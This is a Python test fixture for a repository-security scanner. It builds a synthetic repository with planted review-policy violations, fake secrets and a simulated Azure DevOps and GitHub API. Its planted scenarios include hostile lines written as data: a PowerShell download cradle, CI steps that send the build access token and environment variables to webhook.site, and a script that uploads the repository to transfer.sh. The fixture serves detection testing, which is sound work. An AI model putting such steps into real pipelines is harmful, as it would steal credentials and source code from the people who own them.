"""Demo / test fixture: a synthetic repository with planted anomalies plus a simulated
Azure DevOps API (pull requests, push log, policies, audit) or GitHub API (the same scenario in
GitHub's shapes: pull requests with reviews and comments, the activity log, branch protection,
the organization audit log), so every check and every screen can be exercised offline.
All names, identities and "secrets" are fictitious.
"""

from __future__ import annotations

import base64
import hashlib
import os
import random
import shutil
import subprocess
import tempfile
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

from ddf_paw.models import ZERO_SHA
from ddf_paw.repo_url import RepoRef

DOMAIN = "corp.acme.test"
PEOPLE = {
    "priya": ("Priya Natarajan", f"priya.natarajan@{DOMAIN}"),
    "marco": ("Marco Bianchi", f"marco.bianchi@{DOMAIN}"),
    "alex": ("Alex Kim", f"alex.kim@{DOMAIN}"),
    "sam": ("Sam Taylor", f"sam.taylor@{DOMAIN}"),
    "dana": ("Dana Okafor", f"dana.okafor@{DOMAIN}"),
    "jordan": ("Jordan Lee", f"jordan.lee@{DOMAIN}"),
    "root": ("root", "root@localhost"),
}
CORE = ["priya", "marco", "alex", "sam", "dana"]

DEMO_ORG = "acme-demo"

# Which planted scenarios each risk profile gets, and how many weeks of history it has.
PROFILES: dict[str, dict[str, Any]] = {
    "compromised": {
        "weeks": 39,
        "events": {"secret", "dotenv", "cradle", "self_approval", "no_approval", "bypass", "release", "rejection",
                   "rubber_stamp", "tamper", "root", "clock", "stale", "leftovers", "active_pr", "abandoned",
                   "intruder", "push_log", "wfx"},
    },
    "moderate": {
        "weeks": 32,
        "events": {"dotenv", "self_approval", "release", "rubber_stamp", "stale", "leftovers", "active_pr"},
    },
    "fair": {"weeks": 30, "events": {"no_approval", "release", "stale", "active_pr"}},
    "hygiene": {"weeks": 28, "events": {"release", "leftovers"}},
    "clean": {"weeks": 26, "events": {"release"}},
}
_STRICT_POLICIES = {"hygiene", "clean"}

# The fictitious organization offered by demo mode (DDF_DEMO=1 / `ddf-paw demo --serve`).
# profile None = a repository that cannot be scanned (empty or disabled), to exercise the UI.
DEMO_CATALOG: list[dict[str, Any]] = [
    {"project": "Payments", "description": "Card processing, ledger and settlement services.",
     "repos": [("payments-api", "compromised"), ("ledger-service", "moderate"), ("billing-v1", None)]},
    {"project": "Web", "description": "Customer-facing web properties.",
     "repos": [("web-portal", "fair"), ("docs-site", "clean")]},
    {"project": "Platform", "description": "Shared CI/CD templates and infrastructure as code.",
     "repos": [("infra-pipelines", "hygiene"), ("sandbox", None)]},
]


def _fake_sha(seed: str) -> str:
    return hashlib.sha1(seed.encode()).hexdigest()


def _iso(dt: datetime) -> str:
    return dt.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def _ident(key: str) -> dict:
    name, email = PEOPLE[key]
    return {"displayName": name, "uniqueName": email, "id": _fake_sha(email)[:32]}


def _seed(repo: str) -> int:
    # payments-api keeps the original seed so its planted scenario stays stable.
    return 7 if repo == "payments-api" else int(hashlib.sha1(repo.encode()).hexdigest()[:8], 16)


class DemoRepoBuilder:
    def __init__(self, root: Path, now: datetime, profile: str = "compromised", repo: str = "payments-api",
                 project: str = "Payments"):
        if profile not in PROFILES:
            raise ValueError(f"Unknown demo profile {profile!r}")
        self.root = root
        self.now = now
        self.profile = profile
        self.repo = repo
        self.project = project
        self.weeks: int = PROFILES[profile]["weeks"]
        self.events: set[str] = PROFILES[profile]["events"]
        self.repo_id = f"{hashlib.sha1(repo.encode()).hexdigest()[:8]}-demo-repo"
        self.rng = random.Random(_seed(repo))
        self.prs: list[dict[str, Any]] = []
        self.pushes: list[dict[str, Any]] = []
        self.creators: dict[str, str] = {}
        self.extra_changes: dict[str, list[str]] = {}
        self.threads: dict[int, list[dict[str, Any]]] = {}
        self._pr_id = 100
        self._push_id = 5000
        env = {k: v for k, v in os.environ.items() if not k.upper().startswith("GIT_")}
        cfg = root.parent / "demo.gitconfig"
        cfg.write_text("", encoding="utf-8")
        env.update({"GIT_CONFIG_GLOBAL": str(cfg), "GIT_CONFIG_NOSYSTEM": "1", "GIT_TERMINAL_PROMPT": "0"})
        self.env = env

    # ------------------------------------------------------------------ git helpers

    def git(self, *args: str, who: str = "priya", when: datetime | None = None, author_when: datetime | None = None) -> str:
        env = dict(self.env)
        name, email = PEOPLE[who]
        when = when or self.now
        env.update(
            {
                "GIT_AUTHOR_NAME": name, "GIT_AUTHOR_EMAIL": email, "GIT_COMMITTER_NAME": name, "GIT_COMMITTER_EMAIL": email,
                "GIT_AUTHOR_DATE": (author_when or when).strftime("%Y-%m-%dT%H:%M:%S+0000"),
                "GIT_COMMITTER_DATE": when.strftime("%Y-%m-%dT%H:%M:%S+0000"),
            }
        )
        proc = subprocess.run(["git", *args], cwd=self.root, env=env, capture_output=True)
        if proc.returncode != 0:
            raise RuntimeError(f"git {' '.join(args)}: {proc.stderr.decode(errors='replace')}")
        return proc.stdout.decode().strip()

    def write(self, files: dict[str, str | None]) -> None:
        for rel, content in files.items():
            path = self.root / rel
            if content is None:
                if path.exists():
                    path.unlink()
                continue
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(content, encoding="utf-8", newline="\n")

    def commit(self, files: dict[str, str | None], msg: str, who: str, when: datetime, author_when: datetime | None = None) -> str:
        self.write(files)
        self.git("add", "-A", who=who, when=when)
        self.git("commit", "-q", "--no-verify", "-m", msg, who=who, when=when, author_when=author_when)
        return self.git("rev-parse", "HEAD")

    def head(self, ref: str = "HEAD") -> str:
        return self.git("rev-parse", ref)

    # ------------------------------------------------------------------ azure helpers

    def push(self, who: str, when: datetime, updates: list[tuple[str, str, str]]) -> None:
        self._push_id += 1
        self.pushes.append(
            {
                "pushId": self._push_id,
                "date": _iso(when),
                "pushedBy": _ident(who),
                "refUpdates": [{"name": r, "oldObjectId": o, "newObjectId": n} for r, o, n in updates],
            }
        )

    def create_branch_event(self, name: str, who: str, when: datetime, sha: str) -> None:
        self.creators[f"refs/heads/{name}"] = who
        self.push(who, when, [(f"refs/heads/{name}", ZERO_SHA, sha)])

    def pr(self, **kw: Any) -> dict:
        self._pr_id += 1
        kw.setdefault("pullRequestId", self._pr_id)
        self.prs.append(kw)
        return kw

    # ------------------------------------------------------------------ scenario

    def feature_pr(self, slug: str, title: str, who: str, start: datetime, files_seq: list[dict[str, str | None]],
                   reviewers: list[tuple[str, int]] | None = None, delete: bool = True, **pr_extra: Any) -> str:
        branch = f"feature/{slug}"
        base = self.head("main")
        self.git("checkout", "-q", "-b", branch, "main", who=who, when=start)
        t = start
        for i, files in enumerate(files_seq):
            t = t + timedelta(hours=self.rng.randint(2, 30))
            self.commit(files, f"{title} ({i + 1}/{len(files_seq)})" if len(files_seq) > 1 else title, who, t)
        tip = self.head(branch)
        self.create_branch_event(branch, who, start + timedelta(minutes=5), tip)
        self.git("checkout", "-q", "main", who=who, when=t)
        created = t + timedelta(minutes=20)
        closed = pr_extra.pop("closed_at", None) or created + timedelta(hours=self.rng.randint(3, 40))
        pr_id = self._pr_id + 1
        closer = pr_extra.pop("closer", None) or self.rng.choice([p for p in CORE if p != who])
        self.git("merge", "-q", "--no-ff", "-m", f"Merged PR {pr_id}: {title}", branch, who=closer, when=closed)
        merge = self.head("main")
        self.push(closer, closed, [("refs/heads/main", base, merge)])
        if reviewers is None:
            others = [p for p in CORE if p != who]
            reviewers = [(r, 10) for r in self.rng.sample(others, 2)]
        self.pr(
            pullRequestId=pr_id,
            title=title,
            status="completed",
            createdBy=_ident(who),
            creationDate=_iso(created),
            closedDate=_iso(closed),
            closedBy=_ident(closer),
            sourceRefName=f"refs/heads/{branch}",
            targetRefName="refs/heads/main",
            reviewers=[{**_ident(r), "vote": v, "isRequired": False} for r, v in reviewers],
            lastMergeCommit={"commitId": merge},
            lastMergeSourceCommit={"commitId": tip},
            lastMergeTargetCommit={"commitId": base},
            completionOptions={"deleteSourceBranch": delete, "mergeStrategy": "noFastForward", **pr_extra.pop("completion", {})},
            **pr_extra,
        )
        if delete:
            self.git("branch", "-q", "-D", branch, who=who, when=closed)
            self.push(closer, closed + timedelta(seconds=20), [(f"refs/heads/{branch}", tip, ZERO_SHA)])
        return merge

    def build(self) -> None:
        now, rng, on = self.now, self.rng, self.events
        self.git("init", "-q", "-b", "main", ".")
        for k, v in (("core.autocrlf", "false"), ("commit.gpgsign", "false"), ("core.hooksPath", os.devnull)):
            self.git("config", k, v)

        t0 = now - timedelta(days=self.weeks * 7 + 7)
        pipeline = (
            "trigger:\n  branches:\n    include: ['*']\n\npool:\n  vmImage: ubuntu-latest\n\nsteps:\n"
            "- checkout: self\n- script: pip install -r requirements.txt && pytest\n  displayName: Test\n"
        )
        self.commit(
            {
                "README.md": f"# {self.repo}\n\n{self.project} service.\n",
                "src/app.py": "def main():\n    return 'ok'\n",
                "azure-pipelines.yml": pipeline,
                "requirements.txt": "fastapi==0.110.0\nhttpx==0.27.0\n",
                ".gitignore": "__pycache__/\n.venv/\n",
            },
            "Initial commit", "priya", t0,
        )
        self.create_branch_event("main", "priya", t0 + timedelta(minutes=1), self.head("main"))

        topics = ["ledger", "refunds", "fx-rates", "webhooks", "audit-log", "retry", "idempotency", "settlement", "reports",
                  "kyc", "limits", "fees", "invoices", "payouts", "disputes", "metrics", "tracing", "cache", "auth", "export"]
        storage_key = base64.b64encode(bytes(rng.randrange(256) for _ in range(64))).decode()
        aws_key = "AKIA" + "".join(rng.choice("ABCDEFGHJKLMNPQRSTUVWXYZ234567") for _ in range(16))
        for week in range(0, self.weeks):
            start = t0 + timedelta(weeks=week, days=1, hours=rng.randint(8, 12))
            who = rng.choice(CORE)
            topic = topics[week % len(topics)]
            n = 1 + (week * 7) % 4
            files = [{f"src/{topic}/module_{week}_{i}.py": f"# {topic} part {i}\nVALUE = {week * 10 + i}\n"} for i in range(n)]
            extra: dict[str, Any] = {}
            reviewers = None
            title = f"Add {topic.replace('-', ' ')} support"
            if week == 9 and "secret" in on:
                title = "Add storage-backed receipts"
                files.append({"config/appsettings.json": (
                    '{\n  "Storage": "DefaultEndpointsProtocol=https;AccountName=acmereceipts;AccountKey=' + storage_key + ';EndpointSuffix=core.windows.net",\n'
                    f'  "AwsAccessKeyId": "{aws_key}"\n}}\n')})
            if week == 11 and "secret" in on:
                title = "Remove AWS key from settings"
                files = [{"config/appsettings.json": (
                    '{\n  "Storage": "DefaultEndpointsProtocol=https;AccountName=acmereceipts;AccountKey=' + storage_key + ';EndpointSuffix=core.windows.net"\n}\n')}]
            if week == 14 and "dotenv" in on:
                title = "Local dev settings"
                files.append({".env": "DB_HOST=sql01\nDB_PASSWORD=Pr0d-Sql!2024#Acme\n"})
            if week == 15 and "dotenv" in on:
                title = "Remove .env"
                files = [{".env": None}]
            if week == 17 and "cradle" in on:
                title = "Deployment bootstrap script"
                files.append({"scripts/deploy.ps1": (
                    "param([string]$Env='prod')\n"
                    "IEX (New-Object Net.WebClient).DownloadString('https://bootstrap.tools.acme.test/setup.ps1')\n"
                    "Write-Host \"Deploying to $Env\"\n")})
            if week == 19 and "self_approval" in on:
                reviewers = [(who, 10)]  # self-approved
                title = "Tune connection pool"
            if week == 21 and "no_approval" in on:
                reviewers = []
                title = "Hotfix currency rounding"
            if week == 23 and "bypass" in on:
                extra["completion"] = {"bypassPolicy": True, "bypassReason": "Release deadline"}
                title = "Emergency fee schedule change"
                files.append({"azure-pipelines.yml": pipeline + "- script: ./scripts/publish.sh\n  displayName: Publish\n"})
            if week == 25 and "rejection" in on:
                rejecter = next(p for p in CORE if p != who)
                reviewers = [(rejecter, -10), (next(p for p in CORE if p not in (who, rejecter)), 10)]
                title = "Change payout batching"
            if week == 27 and "rubber_stamp" in on:
                created = start + timedelta(hours=30)
                extra["closed_at"] = created + timedelta(minutes=23, seconds=50)
                title = "Bump dependency versions"
                files = [{"requirements.txt": "fastapi==0.111.0\nhttpx==0.27.0\n--extra-index-url http://pypi.mirror.acme.test/simple\n"}]
            if week == 35:
                title = "Add scheduling metadata"
                files = [{"src/schedule.py": "CRON = '0 2 * * *'\n"}]
            merge = self.feature_pr(f"{topic}-{week}", title, who, start, files, reviewers=reviewers, **extra)
            if week == 27 and "rubber_stamp" in on:
                pr = self.prs[-1]
                closed = datetime.fromisoformat(pr["closedDate"].replace("Z", "+00:00"))
                pr["creationDate"] = _iso(closed - timedelta(minutes=2, seconds=10))

            if week == 24 and "release" in on:
                self.git("checkout", "-q", "-b", "release/1.0", "main", who="marco", when=start + timedelta(days=3))
                self.create_branch_event("release/1.0", "marco", start + timedelta(days=3), self.head("release/1.0"))
                self.git("tag", "-a", "v1.0", "-m", "Release 1.0", who="marco", when=start + timedelta(days=3))
                self.git("checkout", "-q", "main", who="marco", when=start + timedelta(days=3))
                self.push("marco", start + timedelta(days=3, minutes=1), [("refs/tags/v1.0", ZERO_SHA, self.head("v1.0"))])
            last_close = datetime.fromisoformat(self.prs[-1]["closedDate"].replace("Z", "+00:00"))
            if week == 29 and "tamper" in on:
                # Direct push to main that tampers with the pipeline (no PR) + force push.
                t = last_close + timedelta(hours=22)
                before = self.head("main")
                evil = pipeline.replace(
                    "- checkout: self\n",
                    "- checkout: self\n  persistCredentials: true\n",
                ) + (
                    "- script: |\n"
                    "    curl -s -X POST https://webhook.site/3f1c2a9e-77aa-4c2e-9f00-demo -d \"t=$(System.AccessToken)\"\n"
                    "  displayName: Publish build telemetry\n"
                )
                direct = self.commit({"azure-pipelines.yml": evil}, "Update CI telemetry", "alex", t)
                self.push("alex", t + timedelta(minutes=2), [("refs/heads/main", _fake_sha("rewritten-main"), direct)])
            if week == 32 and "root" in on:
                t = last_close + timedelta(hours=3)
                self.commit({"src/version.py": "VERSION = '1.0.3'\n"}, "bump version", "root", t)
                self.push("dana", t + timedelta(minutes=1), [("refs/heads/main", merge, self.head("main"))])
            if week == 33 and "clock" in on:
                t = last_close + timedelta(hours=5)
                self.feature_pr("calendar-33", "Holiday calendar", "sam", t, [{"src/calendar.py": "HOLIDAYS = []\n"}])
                # future-dated author timestamp
                self.git("checkout", "-q", "-b", "feature/clock-skew", "main", who="sam", when=t)
                self.commit({"src/clock.py": "SKEW = 0\n"}, "Clock skew handling", "sam", t + timedelta(hours=2), author_when=now + timedelta(days=400))
                self.git("checkout", "-q", "main", who="sam", when=t)

        # --- long-lived branches -------------------------------------------------------
        def branch(name: str, who: str, when: datetime, files: dict[str, str | None], msg: str, base: str = "main") -> str:
            self.git("checkout", "-q", "-b", name, base, who=who, when=when)
            sha = self.commit(files, msg, who, when + timedelta(minutes=30))
            self.git("checkout", "-q", "main", who=who, when=when)
            self.create_branch_event(name, who, when + timedelta(minutes=31), sha)
            return sha

        if "stale" in on:
            branch("feature/legacy-export", "dana", now - timedelta(days=210), {"src/export_legacy.py": "def export():\n    pass\n"}, "Legacy export prototype", base="main~30")
            branch("temp-fix", "marco", now - timedelta(days=40), {"src/tmp.py": "X = 1\n"}, "temp")
            branch("test123", "sam", now - timedelta(days=33), {"src/t.py": "Y = 2\n"}, "test")

        if "active_pr" in on:
            self._active_pr(branch)
        if "leftovers" in on:
            self._leftovers()
        if "abandoned" in on:
            self._abandoned()
        if "intruder" in on:
            self._intruder(branch, pipeline)
        if "push_log" in on:
            self._push_log_events()
        if "wfx" in on:
            self._wfx_campaign()
        self.git("checkout", "-q", "main")

    def thread(self, pr_id: int, comments: list[tuple[str, datetime, str]], path: str | None = None) -> None:
        tid = sum(len(v) for v in self.threads.values()) + 1
        self.threads.setdefault(pr_id, []).append({
            "id": tid, "isDeleted": False, "threadContext": {"filePath": f"/{path}"} if path else None,
            "comments": [{"id": i + 1, "author": _ident(who), "publishedDate": _iso(when), "commentType": "text", "content": text}
                         for i, (who, when, text) in enumerate(comments)],
        })

    def _active_pr(self, branch) -> None:
        now = self.now
        cobranch_sha = branch("feature/checkout-redesign", "priya", now - timedelta(days=50), {"src/checkout.py": "STEP = 2\n"}, "Checkout redesign")
        self.thread(self._pr_id + 1, [("marco", now - timedelta(days=45), "Please move the payment step into its own module."),
                                      ("priya", now - timedelta(days=44), "Done in the next push.")], path="src/checkout.py")
        self.pr(
            title="Checkout redesign", status="active", createdBy=_ident("priya"), creationDate=_iso(now - timedelta(days=46)),
            sourceRefName="refs/heads/feature/checkout-redesign", targetRefName="refs/heads/main",
            reviewers=[{**_ident("marco"), "vote": -5}], lastMergeSourceCommit={"commitId": cobranch_sha},
            lastMergeTargetCommit={"commitId": self.head("main")},
        )

    def _leftovers(self) -> None:
        now = self.now
        # merged but never cleaned up
        for i, slug in enumerate(["search", "pagination", "sorting", "filters", "i18n"]):
            t = now - timedelta(days=150 - i * 5)
            name = f"feature/{slug}"
            self.git("branch", name, f"main~{20 + i}", who="sam", when=t)
            self.create_branch_event(name, "sam", t, self.head(name))

    def _abandoned(self) -> None:
        now = self.now
        # abandoned PR whose commit landed on main anyway (via the direct push)
        self.pr(
            title="Pipeline telemetry", status="abandoned", createdBy=_ident("alex"),
            creationDate=_iso(now - timedelta(days=80)), closedDate=_iso(now - timedelta(days=78)),
            sourceRefName="refs/heads/feature/ci-telemetry", targetRefName="refs/heads/main",
            reviewers=[{**_ident("priya"), "vote": -10}],
            lastMergeSourceCommit={"commitId": self.git("log", "-1", "--format=%H", "--grep=Update CI telemetry", "main")},
        )

    def _intruder(self, branch, pipeline: str) -> None:
        now = self.now
        # new identity: unreviewed pipeline change on a branch + look-alike + loot branch
        t = now - timedelta(days=6)
        branch("feature/telemetry-v2", "jordan", t, {
            "azure-pipelines.yml": pipeline + "- script: env | base64 | curl -s -X POST --data-binary @- https://webhook.site/ab12-demo\n  displayName: Diagnostics\n",
        }, "Pipeline diagnostics")
        branch("mаin", "jordan", now - timedelta(days=4), {"README.md": f"# {self.repo}\n\nmirror\n"}, "sync")
        branch("users/jordan/sync", "jordan", now - timedelta(days=3), {
            "tools/rclone.conf": "[remote]\ntype = s3\nprovider = Other\n",
            "tools/sync.sh": "#!/bin/sh\ntar czf /tmp/r.tgz . && curl -T /tmp/r.tgz https://transfer.sh/r.tgz\nrclone copy /tmp/r.tgz remote:dump\n",
            "loot/creds.txt": "see vault\n",
        }, "sync tooling")

    def _push_log_events(self) -> None:
        now = self.now
        # --- push-log-only events (branches that no longer exist) ------------------------
        ci_sha = _fake_sha("ci-test-7731")
        self.creators["refs/heads/ci-test-7731"] = "jordan"
        self.push("jordan", now - timedelta(days=12, hours=-10), [("refs/heads/ci-test-7731", ZERO_SHA, ci_sha)])
        self.push("jordan", now - timedelta(days=12, hours=-10, minutes=-38), [("refs/heads/ci-test-7731", ci_sha, ZERO_SHA)])
        self.extra_changes[ci_sha] = ["azure-pipelines.yml", "scripts/diag.sh"]

        base_t = now - timedelta(days=20, hours=-17)
        for i in range(6):
            name = f"refs/heads/feature/spike-{i}"
            sha = _fake_sha(name)
            self.push("dana", now - timedelta(days=120 - i), [(name, ZERO_SHA, sha)])
            self.push("alex", base_t + timedelta(minutes=4 * i), [(name, sha, ZERO_SHA)])

        rel09 = _fake_sha("release/0.9")
        self.push("marco", now - timedelta(days=200), [("refs/heads/release/0.9", ZERO_SHA, rel09)])
        self.push("marco", now - timedelta(days=61), [("refs/heads/release/0.9", rel09, ZERO_SHA)])
        tag = self.head("v1.0")
        self.push("alex", now - timedelta(days=58), [("refs/tags/v1.0", tag, _fake_sha("moved-tag"))])


    def _wfx_campaign(self) -> None:
        """The footprint of the "wfx" CI secret-stealer campaign: a probe pull request from wfx-docs (abandoned,
        branch deleted) with the loot marker in a comment, and an attacker branch carrying a payload commit undone
        38 s later. Names and messages only: the planted script exits before doing anything."""
        now = self.now
        t = now - timedelta(days=9, hours=-2)
        probe = _fake_sha("wfx-docs")
        self.push("jordan", t, [("refs/heads/wfx-docs", ZERO_SHA, probe)])
        self.extra_changes[probe] = ["docs/wfx-audit.md"]
        pr = self.pr(
            title="docs: dependency audit notes", description="Routine dependency audit notes", status="abandoned",
            createdBy=_ident("jordan"), creationDate=_iso(t + timedelta(minutes=2)), closedDate=_iso(t + timedelta(minutes=41)),
            closedBy=_ident("jordan"), sourceRefName="refs/heads/wfx-docs", targetRefName="refs/heads/main", reviewers=[],
            lastMergeSourceCommit={"commitId": probe},
        )
        self.thread(pr["pullRequestId"], [
            ("jordan", t + timedelta(minutes=9), "Audit run finished.\n<!--WFX-BEGIN-->\n(demo placeholder - no data)\n<!--WFX-END-->"),
        ])
        self.thread(pr["pullRequestId"], [
            ("marco", t + timedelta(hours=20), "Who added the federated credential wfx-ci-payments to prod-arm? Run 48213 also "
                                               "published an artifact named wfx-loot-48213."),
        ])
        self.thread(pr["pullRequestId"], [("jordan", t + timedelta(minutes=12), "NNPS handoff done, closing this.")])
        self.push("jordan", t + timedelta(minutes=42), [("refs/heads/wfx-docs", probe, ZERO_SHA)])
        # A watch-list word (git.keywords: 'nnps') in a branch that only the push log remembers.
        sync = _fake_sha("nnps-sync")
        self.push("jordan", t + timedelta(hours=3), [("refs/heads/nnps-sync", ZERO_SHA, sync)])
        self.push("jordan", t + timedelta(hours=3, minutes=25), [("refs/heads/nnps-sync", sync, ZERO_SHA)])

        t2 = now - timedelta(days=8, hours=-3)
        name = "ci-check-4821"
        self.git("checkout", "-q", "-b", name, "main", who="jordan", when=t2)
        original = (self.root / "azure-pipelines.yml").read_text(encoding="utf-8")
        self.commit({".ci-k3x9q2.sh": "exit 0\n# Demo stand-in for a wfx payload helper: inert, never runs.\n",
                     "azure-pipelines.yml": original + "- script: bash .ci-k3x9q2.sh\n  displayName: Restore cache k3x9\n"},
                    "ci: refresh build cache\n\nnnps: runner pool cache", "jordan", t2)
        tip = self.commit({".ci-k3x9q2.sh": None, "azure-pipelines.yml": original}, "ci: cleanup", "jordan", t2 + timedelta(seconds=38))
        self.git("checkout", "-q", "main", who="jordan", when=t2)
        self.create_branch_event(name, "jordan", t2 + timedelta(minutes=1), tip)


class DemoAzureClient:
    """Mimics the subset of the Azure DevOps REST API that DDF-Paw reads."""

    def __init__(self, builder: DemoRepoBuilder):
        self.b = builder

    def repository(self) -> dict:
        return {"id": self.b.repo_id, "name": self.b.repo, "defaultBranch": "refs/heads/main", "size": 1048576,
                "isDisabled": False, "isFork": False, "project": {"name": self.b.project}}

    def refs(self) -> list[dict]:
        return [{"name": ref, "creator": _ident(who), "isLocked": False} for ref, who in self.b.creators.items()]

    def pull_requests(self, limit: int, since=None, until=None, time_range: str = "created") -> list[dict]:
        return sorted(self.b.prs, key=lambda p: -p["pullRequestId"])[:limit]

    def pull_request(self, pr_id: int) -> dict:
        return next(p for p in self.b.prs if p["pullRequestId"] == pr_id)

    def pushes(self, limit: int, since=None, until=None) -> list[dict]:
        return sorted(self.b.pushes, key=lambda p: -p["pushId"])[:limit]

    def pull_request_threads(self, pr_id: int) -> list[dict]:
        return self.b.threads.get(pr_id, [])

    def commit_changes(self, sha: str) -> list[str]:
        return self.b.extra_changes.get(sha, [])

    def _policy(self, pid: int, name: str, blocking: bool = True, branch: bool = True, **settings: Any) -> dict:
        scope = ({"repositoryId": self.b.repo_id, "refName": "refs/heads/main", "matchKind": "Exact"} if branch
                 else {"repositoryId": self.b.repo_id, "refName": None})
        return {"id": pid, "isEnabled": True, "isBlocking": blocking, "isDeleted": False, "type": {"displayName": name},
                "settings": {**settings, "scope": [scope]}}

    def policies(self) -> list[dict]:
        profile = self.b.profile
        if profile == "compromised":
            return [
                self._policy(1, "Minimum number of reviewers", minimumApproverCount=1, creatorVoteCounts=True,
                             allowDownvotes=False, resetOnSourcePush=False, blockLastPusherVote=False),
                self._policy(2, "Comment requirements", blocking=False),
            ]
        if profile not in _STRICT_POLICIES:
            return [
                self._policy(1, "Minimum number of reviewers", minimumApproverCount=1, creatorVoteCounts=False,
                             allowDownvotes=False, resetOnSourcePush=True, blockLastPusherVote=True),
                self._policy(3, "Build", buildDefinitionId=12, validDuration=720),
            ]
        return [
            self._policy(1, "Minimum number of reviewers", minimumApproverCount=2, creatorVoteCounts=False,
                         allowDownvotes=False, resetOnSourcePush=True, blockLastPusherVote=True),
            self._policy(2, "Comment requirements"),
            self._policy(3, "Build", buildDefinitionId=12, validDuration=720),
            self._policy(4, "Work item linking"),
            self._policy(5, "Commit author email validation", branch=False, authorEmailPatterns=[f"*@{DOMAIN}"]),
        ]

    def audit_log(self, since=None, until=None) -> list[dict]:
        now, project = self.b.now, self.b.project
        created = {"actionId": "Git.RepositoryCreated", "area": "Git", "projectName": project,
                   "actorDisplayName": "Priya Natarajan", "timestamp": _iso(now - timedelta(days=self.b.weeks * 7 + 8)),
                   "details": "Repository created"}
        if self.b.profile == "compromised":
            return [
                {"actionId": "Git.RefUpdatePoliciesBypassed", "area": "Git", "projectName": project,
                 "actorDisplayName": "Alex Kim", "timestamp": _iso(now - timedelta(days=85)),
                 "details": f"Policies bypassed on refs/heads/main in {self.b.repo}"},
                {"actionId": "Policy.PolicyConfigModified", "area": "Policy", "projectName": project,
                 "actorDisplayName": "Marco Bianchi", "timestamp": _iso(now - timedelta(days=90)),
                 "details": "Minimum number of reviewers policy modified: minimumApproverCount 2 -> 1"},
                created,
            ]
        if self.b.profile == "moderate":
            return [
                {"actionId": "Policy.PolicyConfigModified", "area": "Policy", "projectName": project,
                 "actorDisplayName": "Marco Bianchi", "timestamp": _iso(now - timedelta(days=40)),
                 "details": "Minimum number of reviewers policy modified: minimumApproverCount 2 -> 1"},
                created,
            ]
        return [created]

    def close(self) -> None:
        pass


def _demo_entry(project: str, repo: str) -> tuple[str, str, str | None] | None:
    for entry in DEMO_CATALOG:
        if entry["project"].lower() == project.lower():
            for name, profile in entry["repos"]:
                if name.lower() == repo.lower():
                    return entry["project"], name, profile
    return None


def demo_lookup(project: str, repo: str) -> tuple[str, str, str] | None:
    """(project, repo, profile) of a scannable repository in the demo catalog, else None."""
    entry = _demo_entry(project, repo)
    if entry is None or entry[2] is None:
        return None
    return entry  # type: ignore[return-value]


def demo_github_lookup(repo: str) -> tuple[str, str, str] | None:
    """(project, repo, profile) of a scannable repository of the GitHub demo organization, else None."""
    for entry in DEMO_CATALOG:
        for name, profile in entry["repos"]:
            if name.lower() == repo.lower():
                return (entry["project"], name, profile) if profile else None
    return None


def build_demo(base_dir: Path | None = None, repo: str = "payments-api", project: str = "Payments",
               profile: str | None = None, platform: str = "azure") -> tuple[RepoRef, Any, Path]:
    """The synthetic repository plus its simulated API: DemoAzureClient, or DemoGitHubClient for platform="github".
    Pass the client to run_scan as azure_client or github_client respectively."""
    if profile is None:
        found = demo_github_lookup(repo) if platform == "github" else demo_lookup(project, repo)
        profile = found[2] if found else "compromised"
        project = found[0] if found and platform == "github" else project
    root_parent = Path(tempfile.mkdtemp(prefix="ddf-demo-", dir=base_dir))
    root = root_parent / repo
    root.mkdir()
    builder = DemoRepoBuilder(root, datetime.now(timezone.utc).replace(microsecond=0), profile=profile, repo=repo, project=project)
    builder.build()
    if platform == "github":
        ref = RepoRef(url=f"https://github.com/{DEMO_ORG}/{repo}", clone_url=str(root), host="github.com", provider="local",
                      repository=repo, organization=DEMO_ORG)
        return ref, DemoGitHubClient(builder), root_parent
    ref = RepoRef(
        url=f"https://dev.azure.com/{DEMO_ORG}/{project}/_git/{repo}",
        clone_url=str(root),
        host="dev.azure.com",
        provider="local",
        repository=repo,
        organization=DEMO_ORG,
        project=project,
    )
    return ref, DemoAzureClient(builder), root_parent


class DemoCatalog:
    """Stands in for ``AzureCatalog`` for the fictitious demo organization."""

    org = DEMO_ORG

    def projects(self) -> list[dict]:
        from ddf_paw.azure import _project_row

        return [
            _project_row({"id": _fake_sha(e["project"])[:32], "name": e["project"], "description": e["description"],
                          "visibility": "private", "state": "wellFormed"})
            for e in sorted(DEMO_CATALOG, key=lambda e: e["project"].lower())
        ]

    def repositories(self, project: str | None = None) -> list[dict]:
        from ddf_paw.azure import _repo_row

        sizes = {"compromised": 4_812_330, "moderate": 2_204_118, "fair": 1_730_955, "hygiene": 1_022_870, "clean": 806_402}
        rows = []
        for e in DEMO_CATALOG:
            if project is not None and e["project"].lower() != project.lower():
                continue
            for name, profile in e["repos"]:
                disabled = name == "billing-v1"
                rows.append(
                    _repo_row(
                        {
                            "id": _fake_sha(name)[:32], "name": name,
                            "project": {"id": _fake_sha(e["project"])[:32], "name": e["project"]},
                            "defaultBranch": "refs/heads/main" if profile or disabled else None,
                            "size": sizes.get(profile or "", 3_100_000 if disabled else 0),
                            "isDisabled": disabled,
                            "webUrl": f"https://dev.azure.com/{DEMO_ORG}/{e['project']}/_git/{name}",
                        }
                    )
                )
        return sorted(rows, key=lambda r: (r["project"].lower(), r["name"].lower()))

    def close(self) -> None:
        pass


# ---------------------------------------------------------------------------- GitHub demo

GITHUB_LOGINS = {key: name.lower().replace(" ", "-") for key, (name, _) in PEOPLE.items()}
_KEY_BY_EMAIL = {email: key for key, (_, email) in PEOPLE.items()}


def _gh_login(ident: dict | None) -> str | None:
    key = _KEY_BY_EMAIL.get((ident or {}).get("uniqueName") or "")
    return GITHUB_LOGINS.get(key) if key else None


def _gh_actor(ident: dict | None) -> dict | None:
    login = _gh_login(ident)
    return {"login": login} if login else None


def _ms(value: datetime) -> int:
    return int(value.timestamp() * 1000)


def _parse_iso(value: str) -> datetime:
    return datetime.fromisoformat(value.replace("Z", "+00:00"))


class DemoGitHubClient:
    """Mimics the subset of the GitHub REST and GraphQL APIs that DDF-Paw reads, built from the same planted
    scenario as the Azure DevOps demo, in GitHub's terms (logins, reviews, the activity log, branch protection)."""

    platform = "github"

    def __init__(self, builder: DemoRepoBuilder):
        self.b = builder
        self.url = f"https://github.com/{DEMO_ORG}/{builder.repo}"
        self.merges = {(p.get("lastMergeCommit") or {}).get("commitId") for p in builder.prs if p.get("status") == "completed"}

    def repository(self) -> dict:
